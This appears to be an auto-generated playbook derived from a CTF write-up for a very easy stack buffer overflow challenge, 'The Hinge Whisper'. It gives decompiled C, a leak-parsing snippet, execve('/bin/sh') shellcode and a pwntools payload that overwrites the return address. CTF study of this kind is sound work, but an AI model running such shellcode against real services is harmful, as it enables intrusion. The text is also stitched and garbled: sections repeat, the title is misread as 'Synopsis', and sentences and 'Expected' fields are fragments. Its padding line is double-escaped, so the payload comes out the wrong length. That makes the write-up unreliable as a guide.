# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EDAC6E3DEA760973`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: pwn/The Hinge Whisper/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/The%20Hinge%20Whisper/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

The Hinge Whisper ​ 11th May 2026 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Very Easy ​ Classification: Official

## Concept

The Hinge Whisper ​ 11th May 2026 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Very Easy ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic understanding of x86-64 assembly
- Knowledge of Linux syscalls (execve)
- Familiarity with stack layout (buffer, saved RBP, return address)

## Tools

python, pwntools, checksec, file, ghidra

## Phases

### analysis: Disassembly

Using Ghidra, the decompiled service_hatch() function looks like this: And main() is equally simple:

```c
void service_hatch(void) {
  long in_FS_OFFSET;
  char keyway [64];
  
  printf("  [+] The keyway sits at: %p\n",keyway);
  printf("  [+] Forge your latch-key: ");
  fflush(stdout);
  read(0,keyway,0x50);
  return;
}
```

### analysis: Disassembly (command 2)

Using Ghidra, the decompiled service_hatch() function looks like this: And main() is equally simple:

```c
int main(void) {
  setvbuf(stdout,(char *)0x0,2,0);
  setvbuf(stdin,(char *)0x0,2,0);
  banner();
  service_hatch();
  printf("\n  [*] The lock clicks shut. Nothing happens.\n");
  return 0;
}
```

### analysis: Stage 1 — Read the leak

We parse the leaked address from the program output:

```python
r.recvuntil(b'at: ')
keyway_addr = int(r.recvline().strip(), 16)
```

### analysis: Stage 2 — Forge the latch-key

We write a small execve("/bin/sh") shellcode in x86-64 assembly. A compact 28-byte version looks like this: We assemble this with pwntools or nasm, then construct the payload: The layout on the stack becomes: When service_hatch() returns, it pops our forged address into RIP and begins executing the bytes we carved into the keyway. Since the stack is executable and we know the exact address, there is no guesswork.

```nasm
xor  rsi, rsi          ; argv = NULL
push rsi               ; null terminator on stack
mov  rdi, 0x68732f2f6e69622f  ; "/bin/sh" in little-endian
push rdi               ; push the string
mov  rdi, rsp          ; rdi = pointer to "/bin/sh"
xor  rdx, rdx          ; envp = NULL
xor  rax, rax          ; clear rax before setting syscall number
mov  al, 0x3b          ; syscall number for execve
syscall                ; invoke the kernel
```

**Expected:** returns, it pops our forged address into RIP and begins executing the bytes we carved into the keyway.

### analysis: Stage 2 — Forge the latch-key (command 2)

We write a small execve("/bin/sh") shellcode in x86-64 assembly. A compact 28-byte version looks like this: We assemble this with pwntools or nasm, then construct the payload: The layout on the stack becomes: When service_hatch() returns, it pops our forged address into RIP and begins executing the bytes we carved into the keyway. Since the stack is executable and we know the exact address, there is no guesswork.

```python
shellcode = asm('''
    xor  rsi, rsi
    push rsi
    mov  rdi, 0x68732f2f6e69622f
    push rdi
    mov  rdi, rsp
    xor  rdx, rdx
    xor  rax, rax
    mov  al, 0x3b
    syscall
''')

payload  = shellcode
payload += b'\\x90' * (64 - len(shellcode))   # fill the 64-byte keyway
payload += p64(0xdeadbeef)                    # saved RBP (dummy value)
payload += p64(keyway_addr)                   # return address -> our shellcode
```

**Expected:** returns, it pops our forged address into RIP and begins executing the bytes we carved into the keyway.

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `pwn/The Hinge Whisper/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/The%20Hinge%20Whisper/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
